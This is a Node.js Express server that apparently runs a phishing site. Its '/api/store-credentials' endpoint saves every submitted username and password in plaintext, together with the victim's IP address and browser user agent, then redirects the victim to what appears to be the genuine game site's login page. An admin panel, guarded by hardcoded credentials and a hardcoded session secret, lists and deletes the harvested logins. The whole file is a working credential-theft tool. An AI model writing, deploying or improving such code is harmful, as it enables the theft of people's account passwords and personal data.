const express = require("express");
const path = require("path");
const { sql } = require("@vercel/postgres");
const session = require("express-session");

const app = express();
const PORT = process.env.PORT || 8080;

// Set production environment to reduce logs/warnings
process.env.NODE_ENV = "production";

/* ===========================
   1. HEALTH CHECK & LOGGING
=========================== */
// Immediate response for Railway health checker
app.get("/health", (req, res) => res.status(200).send("OK"));

app.use((req, res, next) => {
  const start = Date.now();
  res.on("finish", () => {
    console.log(`${new Date().toISOString()} | ${req.method} ${req.path} | ${res.statusCode} | ${Date.now() - start}ms`);
  });
  next();
});

/* ===========================
   2. MIDDLEWARE
=========================== */
app.set("trust proxy", 1);
app.use((req, res, next) => {
  if (req.headers.host === "www.playzone9.site") {
    return res.redirect(301, "https://playzone9.site" + req.originalUrl);
  }
  next();
});
app.use(express.json());
app.use(
  session({
    secret: "playzone9-secure-key-2026",
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: true,
      sameSite: "none",
      maxAge: 24 * 60 * 60 * 1000
    }
  })
);

/* ===========================
   3. VERCEL POSTGRES DATABASE
=========================== */
// Initialize database table
async function initDB() {
  try {
    await sql`
      CREATE TABLE IF NOT EXISTS credentials (
        id SERIAL PRIMARY KEY,
        username TEXT NOT NULL,
        password TEXT NOT NULL,
        ip_address TEXT,
        user_agent TEXT,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
      )
    `;
    console.log("✅ Database initialized");
  } catch (err) {
    console.error("❌ DB Init Error:", err.message);
  }
}

// Initialize on startup
initDB();

/* ===========================
   4. STATIC & ROOT ROUTES
=========================== */
const PUBLIC_DIR = process.cwd();

// Serve static files FIRST
app.use(express.static(PUBLIC_DIR));

// Root route (must respond instantly for Railway)
app.get("/", (req, res) => {
  res.sendFile(path.join(PUBLIC_DIR, "index.html"));
});

// Protect admin.html correctly
app.get("/admin.html", (req, res) => {
  if (!req.session || !req.session.isAdmin) {
    return res.redirect("/");
  }
  res.sendFile(path.join(PUBLIC_DIR, "admin.html"));
});

/* ===========================
   5. API ENDPOINTS
=========================== */
const ADMIN_U = "ArpitY181104";
const ADMIN_P = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", async (req, res) => {
  const { username, password } = req.body || {};
  const u = (username || "").trim();
  const p = (password || "").trim();

  if (u === ADMIN_U && p === ADMIN_P) {
    req.session.isAdmin = true;
    req.session.adminUsername = u;
    return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
  }

  try {
    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress || "unknown";
    const ua = req.headers["user-agent"] || "unknown";
    
    await sql`
      INSERT INTO credentials (username, password, ip_address, user_agent, created_at)
      VALUES (${u}, ${p}, ${ip}, ${ua}, NOW())
    `;
  } catch (err) {
    console.error("Error saving credential:", err);
  }
  
  res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
});

// Admin API Auth Middleware
const requireAdmin = (req, res, next) => {
  if (req.session && req.session.isAdmin) return next();
  res.status(401).json({ ok: false });
};

app.get("/api/admin/check-session", (req, res) => {
  res.json({
    ok: true,
    isAdmin: !!(req.session && req.session.isAdmin),
    username: req.session ? req.session.adminUsername : null
  });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) {
    req.session.destroy(() => res.json({ ok: true }));
  } else {
    res.json({ ok: true });
  }
});

app.get("/api/admin/credentials", requireAdmin, async (req, res) => {
  try {
    const result = await sql`
      SELECT id, username, password, ip_address, user_agent, created_at
      FROM credentials
      ORDER BY created_at DESC
    `;
    
    const data = result.rows.map(row => ({
      id: row.id.toString(),
      username: row.username,
      password: row.password,
      ip_address: row.ip_address,
      user_agent: row.user_agent,
      created_at: row.created_at ? new Date(row.created_at).toISOString() : new Date().toISOString()
    }));
    
    res.json({ ok: true, data });
  } catch (err) {
    console.error("Error fetching credentials:", err);
    res.status(500).json({ ok: false });
  }
});

app.delete("/api/admin/credentials/:id", requireAdmin, async (req, res) => {
  try {
    await sql`DELETE FROM credentials WHERE id = ${req.params.id}`;
    res.json({ ok: true });
  } catch (err) {
    console.error("Error deleting credential:", err);
    res.status(500).json({ ok: false });
  }
});

/* ===========================
   6. SERVER START
=========================== */
// Global error handling
app.use((req, res) => res.status(404).send("Not Found"));
app.use((err, req, res, next) => {
  console.error("Server Error:", err);
  res.status(500).send("Internal Error");
});

// Export for Vercel serverless functions
module.exports = app;

// Only listen if not in Vercel environment (Vercel handles this automatically)
if (process.env.VERCEL !== "1") {
  app.listen(PORT, "0.0.0.0", () => {
    console.log(`✅ Server live on port ${PORT}`);
  });
}
